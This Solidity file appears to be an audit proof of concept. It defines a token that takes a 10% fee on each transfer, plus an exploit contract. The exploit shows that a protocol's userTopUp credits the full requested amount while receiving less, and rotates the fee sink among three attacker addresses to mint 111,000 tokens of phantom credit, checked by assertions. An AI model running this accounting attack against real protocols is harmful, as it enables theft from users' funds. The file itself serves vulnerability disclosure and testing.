// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract FeeToken_9020_L04b1_r3 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint256 public totalSupply;
    address public feeSink;
    address public owner;
    uint256 public feeBps = 1000; // 10%

    constructor() {
        owner = msg.sender;
    }

    function setFeeSink(address s) external {
        require(msg.sender == owner, "not owner");
        feeSink = s;
    }

    function mint(address to, uint256 amt) external {
        require(msg.sender == owner, "not owner");
        balanceOf[to] += amt;
        totalSupply += amt;
    }

    function approve(address sp, uint256 amt) external returns (bool) {
        allowance[msg.sender][sp] = amt;
        return true;
    }

    function transfer(address to, uint256 amt) external returns (bool) {
        _transfer(msg.sender, to, amt);
        return true;
    }

    function transferFrom(address from, address to, uint256 amt) external returns (bool) {
        uint256 a = allowance[from][msg.sender];
        require(a >= amt, "allowance");
        allowance[from][msg.sender] = a - amt;
        _transfer(from, to, amt);
        return true;
    }

    function _transfer(address from, address to, uint256 amt) internal {
        require(balanceOf[from] >= amt, "balance");
        uint256 fee = (amt * feeBps) / 10000;
        uint256 net = amt - fee;
        balanceOf[from] -= amt;
        balanceOf[to] += net;
        if (fee > 0 && feeSink != address(0)) {
            balanceOf[feeSink] += fee;
        }
    }

    function decimals() external pure returns (uint8) {
        return 18;
    }
}

contract Exploit_9020_L04b1_r3 is ExhibitHarness {
    FeeToken_9020_L04b1_r3 internal feeToken;
    address internal constant A = address(0xA1);
    address internal constant B = address(0xB2);
    address internal constant C = address(0xC3);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("broken_invariant", 1);
        _impact("phantom_credit", 111_000e18);

        feeToken = new FeeToken_9020_L04b1_r3();
        // Admin must enable the token as a payment address (limiting condition).
        blueprint.addPaymentAddress(address(feeToken));

        _attacker(A);
        _attacker(B);
        _attacker(C);
        _measureToken(address(feeToken));
        _protocol(address(blueprint));

        feeToken.mint(A, 1_000_000e18);

        uint256 feeWalletBefore = feeToken.balanceOf(blueprint.feeCollectionWalletAddress());
        uint256 creditBefore = blueprint.userTopUpMp(A, address(feeToken))
            + blueprint.userTopUpMp(B, address(feeToken))
            + blueprint.userTopUpMp(C, address(feeToken));

        // A tops up; 10% skim lands in B.
        feeToken.setFeeSink(B);
        vm.prank(A);
        feeToken.approve(address(blueprint), type(uint256).max);
        vm.prank(A);
        blueprint.userTopUp(address(feeToken), 1_000_000e18);

        // B tops up the skim; next 10% skim lands in C.
        uint256 bBal = feeToken.balanceOf(B);
        feeToken.setFeeSink(C);
        vm.prank(B);
        feeToken.approve(address(blueprint), type(uint256).max);
        vm.prank(B);
        blueprint.userTopUp(address(feeToken), bBal);

        // C tops up the next skim; skim lands back in B.
        uint256 cBal = feeToken.balanceOf(C);
        feeToken.setFeeSink(B);
        vm.prank(C);
        feeToken.approve(address(blueprint), type(uint256).max);
        vm.prank(C);
        blueprint.userTopUp(address(feeToken), cBal);

        uint256 feeWalletAfter = feeToken.balanceOf(blueprint.feeCollectionWalletAddress());
        uint256 creditAfter = blueprint.userTopUpMp(A, address(feeToken))
            + blueprint.userTopUpMp(B, address(feeToken))
            + blueprint.userTopUpMp(C, address(feeToken));

        uint256 creditDelta = creditAfter - creditBefore;
        uint256 receivedDelta = feeWalletAfter - feeWalletBefore;

        // Exact accounting: credited = 1_000_000e18 + 100_000e18 + 10_000e18 = 1_110_000e18
        // received = 900_000e18 + 90_000e18 + 9_000e18 = 999_000e18
        // delta = 111_000e18 of phantom credit.
        assertEq(creditDelta, 1_110_000e18, "credit delta mismatch");
        assertEq(receivedDelta, 999_000e18, "received delta mismatch");
        assertEq(creditDelta - receivedDelta, 111_000e18, "phantom credit delta mismatch");
        assertGt(creditDelta, receivedDelta, "no accounting inflation");
    }
}
